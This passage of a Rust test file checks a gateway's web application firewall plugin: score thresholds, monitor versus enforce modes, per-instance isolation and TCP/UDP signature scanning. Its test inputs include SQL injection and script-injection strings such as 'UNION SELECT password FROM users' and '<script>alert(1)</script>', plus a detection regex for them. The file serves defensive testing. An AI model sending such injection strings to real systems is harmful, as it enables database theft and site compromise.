async fn scoring_blocks_on_aggregate_without_any_enforce_rule() {
    // Two monitor-only High hits (5 + 5) cross the threshold of 8. Nothing is
    // set to enforce — the block comes purely from the aggregate score.
    let plugin = waf(json!({
        "mode": "enforce",
        "scoring": { "enabled": true, "block_threshold": 8 }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=<script>union+select+1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("score")
    );
    assert_eq!(
        ctx.metadata.get("waf.score").map(String::as_str),
        Some("10")
    );
}

#[tokio::test]
async fn scoring_records_but_does_not_block_in_monitor_mode() {
    let plugin = waf(json!({
        "mode": "monitor",
        "scoring": { "enabled": true, "block_threshold": 1 }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=union+select+1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(ctx.metadata.get("waf.score").map(String::as_str), Some("5"));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("monitored")
    );
}

#[tokio::test]
async fn scoring_accumulates_across_query_and_body_phases() {
    let plugin = waf(json!({
        "mode": "enforce",
        "scoring": { "enabled": true, "block_threshold": 8 }
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    ctx.set_raw_query_string("q=union+select+1".into());

    // Query phase scores one High (5) — below the threshold, so it passes.
    let result = plugin.authorize(&mut ctx).await;
    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(ctx.metadata.get("waf.score").map(String::as_str), Some("5"));

    // Body phase adds another High (5) → cumulative 10 → blocked.
    let headers = ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(
            &mut ctx,
            &headers,
            br#"{"c":"<script>alert(1)</script>"}"#,
        )
        .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.score").map(String::as_str),
        Some("10")
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("score")
    );
}

#[tokio::test]
async fn scoring_ignores_preexisting_public_score_metadata() {
    let plugin = waf(json!({
        "mode": "enforce",
        "scoring": { "enabled": true, "block_threshold": 8 }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.metadata
        .insert("waf.score".to_string(), "1000".to_string());
    ctx.set_raw_query_string("q=union+select+1".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(ctx.metadata.get("waf.score").map(String::as_str), Some("5"));
}

#[tokio::test]
async fn scoring_with_metadata_disabled_uses_private_state() {
    let plugin = waf(json!({
        "mode": "enforce",
        "log_to_metadata": false,
        "scoring": { "enabled": true, "block_threshold": 8 }
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    ctx.set_raw_query_string("q=union+select+1".into());

    let result = plugin.authorize(&mut ctx).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!ctx.metadata.keys().any(|key| key.starts_with("waf.")));

    let headers = ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(
            &mut ctx,
            &headers,
            br#"{"c":"<script>alert(1)</script>"}"#,
        )
        .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(!ctx.metadata.keys().any(|key| key.starts_with("waf.")));
}

#[tokio::test]
async fn on_body_too_large_block_rejects_when_enforcing() {
    // Fail closed: an oversize body that can't be fully scanned is rejected
    // rather than passed through unscanned.
    let plugin = waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "max_scan_bytes": 4,
        "on_body_too_large": "block"
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(
            &mut ctx,
            &headers,
            b"this body is far larger than four bytes",
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("body_too_large")
    );
    assert_eq!(
        ctx.metadata.get("waf.body_too_large").map(String::as_str),
        Some("true")
    );
}

#[tokio::test]
async fn on_body_too_large_block_in_monitor_mode_does_not_reject() {
    let plugin = waf(json!({
        "mode": "monitor",
        "max_scan_bytes": 4,
        "on_body_too_large": "block"
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(
            &mut ctx,
            &headers,
            b"this body is far larger than four bytes",
        )
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.body_too_large").map(String::as_str),
        Some("true")
    );
}

#[tokio::test]
async fn per_rule_score_override_drives_blocking() {
    // A low-severity rule with an explicit high score blocks on its own.
    let plugin = waf(json!({
        "mode": "enforce",
        "scoring": { "enabled": true, "block_threshold": 8 },
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-SCORE",
            "name": "weighted marker",
            "category": "custom",
            "severity": "low",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "needle",
            "action": "monitor",
            "score": 9
        }]
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=needle".into());

    let result = plugin.authorize(&mut ctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(ctx.metadata.get("waf.score").map(String::as_str), Some("9"));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("score")
    );
}

fn scoring_instance(config_id: &str, pattern: &str, score: u32, threshold: u32) -> Waf {
    waf_with_config_id(
        json!({
            "mode": "enforce",
            "include_default_rules": false,
            "scoring": {
                "enabled": true,
                "block_threshold": threshold,
                "weights": { "info": 0, "low": 1, "medium": 2, "high": 3, "critical": 4 }
            },
            "custom_rules": [{
                "id": format!("CUSTOM-{pattern}"),
                "name": format!("match {pattern}"),
                "category": "custom",
                "severity": "low",
                "target": "query_values",
                "match_kind": "contains",
                "pattern": pattern,
                "action": "monitor",
                "score": score
            }]
        }),
        Some(config_id),
    )
    .unwrap()
}

#[tokio::test]
async fn scoring_isolates_two_instances_when_combined_sum_crosses_threshold() {
    // Issue #2326 reproduction: A scores 5 / threshold 7, B scores 3 / threshold 7.
    // Combined 8 must not cause a reject once scores are instance-owned.
    let alpha = scoring_instance("waf-alpha", "alpha", 5, 7);
    let beta = scoring_instance("waf-beta", "beta", 3, 7);
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=alpha-beta".into());

    assert!(matches!(
        alpha.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert!(matches!(
        beta.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert_eq!(
        ctx.metadata
            .get("waf.instances.waf-alpha.score")
            .map(String::as_str),
        Some("5")
    );
    assert_eq!(
        ctx.metadata
            .get("waf.instances.waf-beta.score")
            .map(String::as_str),
        Some("3")
    );
    assert_eq!(
        ctx.metadata.get("waf.instance_scores").map(String::as_str),
        Some("waf-alpha=5,waf-beta=3")
    );
    assert!(
        !ctx.metadata.contains_key("waf.score"),
        "multi-instance transactions must not emit a conflated waf.score"
    );
    assert!(!ctx.metadata.contains_key("waf.block_reason"));
}

#[tokio::test]
async fn scoring_noncontributing_sibling_preserves_single_instance_metadata() {
    let contributor = scoring_instance("waf-hit", "needle", 5, 10);
    let noncontributor = scoring_instance("waf-miss", "absent", 7, 10);
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=needle".into());

    assert!(matches!(
        contributor.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert!(matches!(
        noncontributor.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert_eq!(ctx.metadata.get("waf.score").map(String::as_str), Some("5"));
    assert_eq!(
        ctx.metadata
            .get("waf.instances.waf-hit.score")
            .map(String::as_str),
        Some("5")
    );
    assert!(!ctx.metadata.contains_key("waf.instances.waf-miss.score"));
    assert!(!ctx.metadata.contains_key("waf.instance_scores"));
}

#[tokio::test]
async fn scoring_preserves_distinct_valid_config_ids_in_metadata() {
    let dotted = scoring_instance("waf.alpha", "needle", 2, 10);
    let underscored = scoring_instance("waf_alpha", "needle", 3, 10);
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=needle".into());

    assert!(matches!(
        dotted.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert!(matches!(
        underscored.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert_eq!(
        ctx.metadata
            .get("waf.instances.waf.alpha.score")
            .map(String::as_str),
        Some("2")
    );
    assert_eq!(
        ctx.metadata
            .get("waf.instances.waf_alpha.score")
            .map(String::as_str),
        Some("3")
    );
    assert_eq!(
        ctx.metadata.get("waf.instance_scores").map(String::as_str),
        Some("waf.alpha=2,waf_alpha=3")
    );
}

#[test]
fn scoring_rejects_invalid_or_blank_config_ids() {
    let config = json!({"scoring": {"enabled": true, "block_threshold": 10}});
    for id in ["", "   ", "bad/id"] {
        let error = match Waf::new_with_config_id(&config, Some(id)) {
            Ok(_) => panic!("invalid id must fail closed"),
            Err(error) => error,
        };
        assert!(error.contains("invalid plugin config id"), "{error}");
    }
}

#[tokio::test]
async fn scoring_direct_construction_uses_standalone_fallback() {
    // Direct/test construction has no plugin_configs[].id. Sibling Waf::new
    // calls must still isolate accumulators under distinct standalone-N labels,
    // and that fallback must not be used once a configured id is supplied.
    let first = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "scoring": { "enabled": true, "block_threshold": 10 },
        "custom_rules": [{
            "id": "CUSTOM-A",
            "category": "custom",
            "severity": "low",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "needle",
            "action": "monitor",
            "score": 5
        }]
    }))
    .unwrap();
    let second = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "scoring": { "enabled": true, "block_threshold": 10 },
        "custom_rules": [{
            "id": "CUSTOM-B",
            "category": "custom",
            "severity": "low",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "needle",
            "action": "monitor",
            "score": 3
        }]
    }))
    .unwrap();
    let configured = scoring_instance("pc-configured", "needle", 2, 10);

    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=needle".into());
    assert!(matches!(
        first.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert!(matches!(
        second.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert!(matches!(
        configured.authorize(&mut ctx).await,
        PluginResult::Continue
    ));

    let standalone_keys: Vec<&str> = ctx
        .metadata
        .keys()
        .filter(|key| key.starts_with("waf.instances.standalone-") && key.ends_with(".score"))
        .map(String::as_str)
        .collect();
    assert_eq!(
        standalone_keys.len(),
        2,
        "two direct Waf::new instances must publish distinct standalone identities, got {standalone_keys:?}"
    );
    assert_eq!(
        ctx.metadata
            .get("waf.instances.pc-configured.score")
            .map(String::as_str),
        Some("2")
    );
    let aggregate = ctx
        .metadata
        .get("waf.instance_scores")
        .map(String::as_str)
        .expect("three contributing instances emit an aggregate");
    assert!(
        aggregate.contains("pc-configured=2"),
        "configured identity must appear beside standalone fallbacks: {aggregate}"
    );
    assert!(
        aggregate.contains("standalone-"),
        "direct construction must keep the standalone fallback: {aggregate}"
    );
}

#[tokio::test]
async fn scoring_instances_use_own_weights_and_thresholds() {
    // Different weights/thresholds: first stays sub-threshold; second crosses
    // only its own threshold from its own contribution.
    let soft = waf_with_config_id(
        json!({
            "mode": "enforce",
            "include_default_rules": false,
            "scoring": {
                "enabled": true,
                "block_threshold": 10,
                "weights": { "info": 0, "low": 1, "medium": 2, "high": 3, "critical": 4 }
            },
            "custom_rules": [{
                "id": "SOFT-HIT",
                "category": "custom",
                "severity": "high",
                "target": "query_values",
                "match_kind": "contains",
                "pattern": "needle",
                "action": "monitor"
            }]
        }),
        Some("waf-soft"),
    )
    .unwrap();
    let hard = waf_with_config_id(
        json!({
            "mode": "enforce",
            "include_default_rules": false,
            "scoring": {
                "enabled": true,
                "block_threshold": 4,
                "weights": { "info": 0, "low": 1, "medium": 2, "high": 5, "critical": 10 }
            },
            "custom_rules": [{
                "id": "HARD-HIT",
                "category": "custom",
                "severity": "high",
                "target": "query_values",
                "match_kind": "contains",
                "pattern": "needle",
                "action": "monitor"
            }]
        }),
        Some("waf-hard"),
    )
    .unwrap();
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=needle".into());

    assert!(matches!(
        soft.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert_eq!(
        ctx.metadata
            .get("waf.instances.waf-soft.score")
            .map(String::as_str),
        Some("3")
    );

    let result = hard.authorize(&mut ctx).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata
            .get("waf.instances.waf-hard.score")
            .map(String::as_str),
        Some("5")
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("score")
    );
    assert_eq!(
        ctx.metadata.get("waf.scoring_instance").map(String::as_str),
        Some("waf-hard")
    );
    assert_eq!(
        ctx.metadata.get("waf.instance_scores").map(String::as_str),
        Some("waf-hard=5,waf-soft=3")
    );
}

#[tokio::test]
async fn scoring_preserves_same_instance_accumulation_across_lifecycle_phases() {
    // Same instance must still accumulate across request metadata, final
    // request body, response headers, and final response body — the shared
    // H1/H2/H3 plugin lifecycle surfaces.
    let plugin = waf_with_config_id(
        json!({
            "mode": "enforce",
            "include_default_rules": false,
            "response_inspection": true,
            "response_body_inspection": true,
            "scoring": { "enabled": true, "block_threshold": 20 },
            "custom_rules": [
                {
                    "id": "PHASE-QUERY",
                    "category": "custom",
                    "severity": "low",
                    "target": "query_values",
                    "match_kind": "contains",
                    "pattern": "qhit",
                    "action": "monitor",
                    "score": 2
                },
                {
                    "id": "PHASE-REQ-BODY",
                    "category": "custom",
                    "severity": "low",
                    "target": "body_text",
                    "match_kind": "contains",
                    "pattern": "bhit",
                    "action": "monitor",
                    "score": 3
                },
                {
                    "id": "PHASE-RESP-HEADER",
                    "category": "custom",
                    "severity": "low",
                    "target": "response_headers",
                    "match_kind": "contains",
                    "pattern": "rhhit",
                    "action": "monitor",
                    "score": 5
                },
                {
                    "id": "PHASE-RESP-BODY",
                    "category": "custom",
                    "severity": "low",
                    "target": "response_body",
                    "match_kind": "contains",
                    "pattern": "rbhit",
                    "action": "monitor",
                    "score": 7
                }
            ]
        }),
        Some("waf-lifecycle"),
    )
    .unwrap();

    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    ctx.set_raw_query_string("q=qhit".into());

    assert!(matches!(
        plugin.authorize(&mut ctx).await,
        PluginResult::Continue
    ));
    assert_eq!(ctx.metadata.get("waf.score").map(String::as_str), Some("2"));

    let req_headers = ctx.headers.clone();
    assert!(matches!(
        plugin
            .on_final_request_body_with_context(&mut ctx, &req_headers, br#"{"n":"bhit"}"#)
            .await,
        PluginResult::Continue
    ));
    assert_eq!(ctx.metadata.get("waf.score").map(String::as_str), Some("5"));

    let mut response_headers = HashMap::from([
        ("content-type".into(), "application/json".into()),
        ("x-trace".into(), "rhhit".into()),
    ]);
    assert!(matches!(
        plugin
            .after_proxy(&mut ctx, 200, &mut response_headers)
            .await,
        PluginResult::Continue
    ));
    assert_eq!(
        ctx.metadata.get("waf.score").map(String::as_str),
        Some("10")
    );

    assert!(matches!(
        plugin
            .finalize_client_visible_response_body(
                &mut ctx,
                200,
                &response_headers,
                br#"{"out":"rbhit"}"#
            )
            .await,
        PluginResult::Continue
    ));
    assert_eq!(
        ctx.metadata.get("waf.score").map(String::as_str),
        Some("17")
    );
    assert_eq!(
        ctx.metadata
            .get("waf.instances.waf-lifecycle.score")
            .map(String::as_str),
        Some("17")
    );
}

#[tokio::test]
async fn scoring_two_instances_lifecycle_shared_across_h1_h2_h3_authorize_path() {
    // H1/H2 and H3 all invoke authorize plugins sequentially until one rejects.
    // Drive the shared plugin lifecycle with two scoring instances and confirm
    // isolation; source pinning below locks the protocol call sites.
    let alpha = scoring_instance("waf-h-alpha", "alpha", 5, 7);
    let beta = scoring_instance("waf-h-beta", "beta", 3, 7);
    let mut ctx = ctx("GET", "/search");
    ctx.set_raw_query_string("q=alpha-beta".into());

    for plugin in [&alpha, &beta] {
        assert!(matches!(
            plugin.authorize(&mut ctx).await,
            PluginResult::Continue
        ));
    }
    assert_eq!(
        ctx.metadata.get("waf.instance_scores").map(String::as_str),
        Some("waf-h-alpha=5,waf-h-beta=3")
    );
}

#[test]
fn scoring_h1_h2_h3_authorize_paths_invoke_plugins_sequentially() {
    let h1_h2 = include_str!("../../../src/proxy/mod.rs");
    let h3 = include_str!("../../../src/http3/server.rs");
    assert!(
        h1_h2.contains("for plugin in authorize_plugins.iter()")
            && h1_h2.contains("plugin.authorize(&mut ctx)"),
        "H1/H2 must run authorize plugins sequentially, including every WAF instance"
    );
    assert!(
        h3.contains("for plugin in authorize_plugins.iter()")
            && h3.contains("plugin.authorize(&mut ctx)"),
        "H3 must run authorize plugins sequentially, including every WAF instance"
    );
}

// ── Stream (TCP/UDP) WAF ─────────────────────────────────────────────────

use ferrum_edge::ConsumerIndex;
use ferrum_edge::config::types::BackendScheme;
use ferrum_edge::plugins::{
    ProxyProtocol, StreamBytesKind, StreamConnectionContext, UdpDatagramContext,
    UdpDatagramDirection, UdpDatagramVerdict, UdpMetadataSink,
};
use std::sync::Arc;

fn stream_ctx(first_bytes: &[u8], kind: StreamBytesKind) -> StreamConnectionContext {
    let mut ctx = StreamConnectionContext::new(
        "203.0.113.10".to_string(),
        "203.0.113.10".to_string(),
        "tcp-proxy".to_string(),
        Some("TCP Proxy".to_string()),
        9000,
        BackendScheme::Tcp,
        Arc::new(ConsumerIndex::new(&[])),
    );
    // `.into()` infers `bytes::Bytes` from the field type — no extra dep.
    ctx.first_bytes = Some(first_bytes.to_vec().into());
    ctx.first_bytes_kind = Some(kind);
    ctx
}

fn udp_ctx(payload: &[u8], kind: StreamBytesKind) -> UdpDatagramContext<'_> {
    UdpDatagramContext {
        client_ip: Arc::from("203.0.113.10"),
        client_ip_addr: std::net::IpAddr::V4(std::net::Ipv4Addr::new(203, 0, 113, 10)),
        proxy_id: Arc::from("udp-proxy"),
        proxy_name: Some(Arc::from("UDP Proxy")),
        listen_port: 9000,
        datagram_size: payload.len(),
        direction: UdpDatagramDirection::ClientToBackend,
        payload,
        payload_kind: kind,
        metadata_sink: None,
        admission_datagram: false,
    }
}

fn sig_waf(mode: &str) -> Waf {
    waf(json!({
        "mode": mode,
        "include_default_rules": false,
        "stream": {
            "signatures": [{
                "id": "STREAM-SQLI-1",
                "pattern": "(?i)union\\s+select",
                "severity": "high",
                "action": "enforce"
            }]
        }
    }))
    .unwrap()
}

/// A raw TCP `StreamConnectionContext` with no captured first bytes — models a
/// peek that timed out or hit EOF before the client sent anything.
fn stream_ctx_absent() -> StreamConnectionContext {
    let mut ctx = stream_ctx_absent_kind(StreamBytesKind::PlaintextWire);
    ctx.first_bytes_kind = None;
    ctx
}

fn stream_ctx_absent_kind(kind: StreamBytesKind) -> StreamConnectionContext {
    let mut ctx = stream_ctx(b"", kind);
    ctx.first_bytes = None;
    ctx.first_bytes_kind = Some(kind);
    ctx
}

fn require_tls_waf(mode: &str) -> Waf {
    waf(json!({
        "mode": mode,
        "include_default_rules": false,
        "stream": { "tcp_require_tls": true }
    }))
    .unwrap()
}

#[tokio::test]
async fn stream_waf_signature_blocks_plaintext_tcp() {
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx(
        b"id=1 UNION SELECT password FROM users",
        StreamBytesKind::PlaintextWire,
    );

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    let md = sctx.metadata.as_ref().expect("metadata set on block");
    assert_eq!(md.get("waf.action").map(String::as_str), Some("blocked"));
    assert_eq!(
        md.get("waf.block_reason").map(String::as_str),
        Some("signature")
    );
    assert_eq!(
        md.get("waf.rule_hits").map(String::as_str),
        Some("STREAM-SQLI-1")
    );
    assert_eq!(md.get("waf.target").map(String::as_str), Some("tcp_stream"));
}

#[tokio::test]
async fn stream_waf_signature_monitor_mode_records_but_allows() {
    let plugin = sig_waf("monitor");
    let mut sctx = stream_ctx(b"id=1 union select 1", StreamBytesKind::PlaintextWire);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
    let md = sctx.metadata.as_ref().expect("metadata set on monitor");
    assert_eq!(md.get("waf.action").map(String::as_str), Some("monitored"));
    assert!(!md.contains_key("waf.block_reason"));
    // The enforce-action signature would reject under `enforce`, so monitor mode
    // records it as a countable would-block alongside the matched rule ids.
    assert_eq!(
        md.get("waf.would_block_reason").map(String::as_str),
        Some("signature")
    );
}

#[tokio::test]
async fn stream_waf_monitor_action_signature_is_not_a_would_block() {
    // A signature whose own `action` is `monitor` never rejects — not even under
    // global `enforce`. It must record the rule hit but NOT a would-block, so the
    // would-block count reflects only signatures that would actually reject. The
    // second signature never matches this payload; it only supplies the enforce
    // action `mode: enforce` now requires, without changing the assertions.
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "stream": {
            "signatures": [
                {
                    "id": "STREAM-PROBE-1",
                    "pattern": "(?i)union\\s+select",
                    "severity": "medium",
                    "action": "monitor"
                },
                {
                    "id": "STREAM-ENFORCE-SENTINEL",
                    "pattern": "(?i)this-pattern-never-matches",
                    "severity": "high",
                    "action": "enforce"
                }
            ]
        }
    }))
    .unwrap();
    let mut sctx = stream_ctx(b"id=1 union select 1", StreamBytesKind::PlaintextWire);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
    let md = sctx.metadata.as_ref().expect("metadata");
    assert_eq!(md.get("waf.action").map(String::as_str), Some("monitored"));
    assert!(md.contains_key("waf.rule_hits"));
    assert!(!md.contains_key("waf.block_reason"));
    assert!(!md.contains_key("waf.would_block_reason"));
}

#[tokio::test]
async fn stream_waf_scans_decrypted_tls_payload() {
    // DecryptedApp = bytes recovered after the proxy terminated TLS. These are
    // L7-inspectable, so a signature still fires.
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx(b"q=1 union select 2", StreamBytesKind::DecryptedApp);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
}

#[tokio::test]
async fn stream_waf_skips_encrypted_passthrough_payload() {
    // EncryptedWire = ciphertext the gateway never decrypts; L7 scanning is
    // meaningless and must not run (no false-positive on encrypted bytes).
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx(b"id=1 union select 1", StreamBytesKind::EncryptedWire);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert!(sctx.metadata.is_none());
}

#[tokio::test]
async fn stream_waf_clean_payload_is_allowed() {
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx(b"GET /health HTTP/1.1\r\n", StreamBytesKind::PlaintextWire);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
}

#[tokio::test]
async fn stream_waf_tcp_require_tls_blocks_non_tls() {
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "stream": { "tcp_require_tls": true }
    }))
    .unwrap();
    let mut sctx = stream_ctx(b"GET / HTTP/1.1\r\n", StreamBytesKind::PlaintextWire);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    let md = sctx.metadata.as_ref().expect("metadata");
    assert_eq!(
        md.get("waf.block_reason").map(String::as_str),
        Some("tcp_require_tls")
    );
}

#[tokio::test]
async fn stream_waf_tcp_require_tls_allows_client_hello() {
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "stream": { "tcp_require_tls": true }
    }))
    .unwrap();
    // TLS record: handshake (0x16), version 0x0301.
    let mut sctx = stream_ctx(
        &[0x16, 0x03, 0x01, 0x00, 0x10, 0x01, 0x00, 0x00, 0x0c],
        StreamBytesKind::PlaintextWire,
    );

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
}

#[tokio::test]
async fn stream_waf_tcp_require_tls_is_noop_after_termination() {
    // On a TLS-terminating frontend the bytes are DecryptedApp; the handshake
    // already proved TLS, so the shape guard must not fire.
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "stream": { "tcp_require_tls": true }
    }))
    .unwrap();
    let mut sctx = stream_ctx(b"GET / HTTP/1.1\r\n", StreamBytesKind::DecryptedApp);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
}

#[tokio::test]
async fn stream_waf_udp_drops_matching_datagram() {
    let plugin = sig_waf("enforce");
    let verdict = plugin
        .on_udp_datagram(&udp_ctx(
            b"q=1 union select 1",
            StreamBytesKind::PlaintextWire,
        ))
        .await;
    assert_eq!(verdict, UdpDatagramVerdict::Drop);
}

#[tokio::test]
async fn stream_waf_udp_forwards_clean_datagram() {
    let plugin = sig_waf("enforce");
    let verdict = plugin
        .on_udp_datagram(&udp_ctx(b"hello world", StreamBytesKind::PlaintextWire))
        .await;
    assert_eq!(verdict, UdpDatagramVerdict::Forward);
}

#[tokio::test]
async fn stream_waf_udp_skips_encrypted_passthrough() {
    let plugin = sig_waf("enforce");
    let verdict = plugin
        .on_udp_datagram(&udp_ctx(
            b"q=1 union select 1",
            StreamBytesKind::EncryptedWire,
        ))
        .await;
    assert_eq!(verdict, UdpDatagramVerdict::Forward);
}

#[test]
fn stream_waf_attaches_to_stream_protocols_when_configured() {
    let plugin = sig_waf("enforce");
    let protocols = plugin.supported_protocols();
    assert!(protocols.contains(&ProxyProtocol::Tcp));
    assert!(protocols.contains(&ProxyProtocol::Udp));
    assert!(protocols.contains(&ProxyProtocol::Http));
    assert!(plugin.requires_stream_first_bytes());
    // Signatures need decrypted bytes scanned on TLS-terminating frontends.
    assert!(plugin.requires_stream_first_bytes_decrypted());
    assert!(plugin.requires_udp_datagram_hooks());
}

#[test]
fn http_only_waf_does_not_attach_to_stream_protocols() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();
    let protocols = plugin.supported_protocols();
    assert!(!protocols.contains(&ProxyProtocol::Tcp));
    assert!(!protocols.contains(&ProxyProtocol::Udp));
    assert!(!plugin.requires_stream_first_bytes());
    assert!(!plugin.requires_udp_datagram_hooks());
}

#[test]
fn stream_waf_rejects_invalid_signature_pattern() {
    let err = Waf::new(&json!({
        "stream": {
            "signatures": [{ "id": "BAD", "pattern": "(unclosed" }]
        }
    }))
    .unwrap_err();
    assert!(
        err.contains("BAD"),
        "error should name the signature: {err}"
    );
}

#[test]
fn stream_waf_require_tls_only_needs_raw_peek_not_decrypted_read() {
    let plugin = require_tls_waf("enforce");
    // Needs the cheap raw peek (to shape-check plain/passthrough bytes)...
    assert!(plugin.requires_stream_first_bytes());
    // ...but NOT the consuming decrypted read: tcp_require_tls is a no-op after
    // TLS termination, so it must not stall a server-first TLS backend.
    assert!(!plugin.requires_stream_first_bytes_decrypted());
    // No signatures → nothing to scan per datagram.
    assert!(!plugin.requires_udp_datagram_hooks());
    // The shape guard inspects the leading TLS record + handshake-type bytes, so
    // it asks the proxy to reassemble that whole prefix before classifying —
    // otherwise a ClientHello split across TCP segments would be misread as a
    // short non-TLS chunk and rejected in enforce mode.
    assert_eq!(plugin.stream_first_bytes_min_len(), 6);
}

#[test]
fn stream_waf_first_bytes_min_len_only_set_for_tls_shape_guard() {
    // Signature scanning has no minimum prefix (it matches whatever opening
    // bytes arrive), so a guard-less stream config keeps the cheap single-peek
    // behavior — a non-zero minimum would needlessly stall protocols whose
    // legitimate opening message is shorter than a TLS record header.
    assert_eq!(sig_waf("enforce").stream_first_bytes_min_len(), 0);
    // An HTTP-only WAF never captures stream first bytes at all.
    assert_eq!(
        waf(json!({ "mode": "monitor" }))
            .unwrap()
            .stream_first_bytes_min_len(),
        0
    );
}

#[tokio::test]
async fn stream_waf_udp_monitor_hit_records_metadata_via_sink() {
    // A UDP signature match must record `waf.*` onto the session metadata sink so
    // the hit rides the stream transaction summary by default (log_to_metadata is
    // on), not only when log_to_stdout is enabled — parity with the TCP path.
    let plugin = sig_waf("monitor");
    let meta = std::sync::Mutex::new(ferrum_edge::plugins::MetadataMap::default());
    let mut ctx = udp_ctx(b"q=1 union select 1", StreamBytesKind::PlaintextWire);
    ctx.metadata_sink = Some(UdpMetadataSink::new(&meta));

    let verdict = plugin.on_udp_datagram(&ctx).await;
    assert_eq!(verdict, UdpDatagramVerdict::Forward); // monitor mode forwards

    let recorded = meta.lock().unwrap();
    assert_eq!(
        recorded.get("waf.target").map(String::as_str),
        Some("udp_stream")
    );
    assert_eq!(
        recorded.get("waf.action").map(String::as_str),
        Some("monitored")
    );
    assert_eq!(
        recorded.get("waf.severity").map(String::as_str),
        Some("high")
    );
    assert!(
        recorded.contains_key("waf.rule_hits"),
        "matched rule ids should be recorded"
    );
    // The enforce-action signature would reject under `enforce`, so monitor mode
    // records the would-block reason for parity with the TCP path.
    assert!(!recorded.contains_key("waf.block_reason"));
    assert_eq!(
        recorded.get("waf.would_block_reason").map(String::as_str),
        Some("signature")
    );
}

#[tokio::test]
async fn stream_waf_udp_enforce_hit_records_blocked_metadata() {
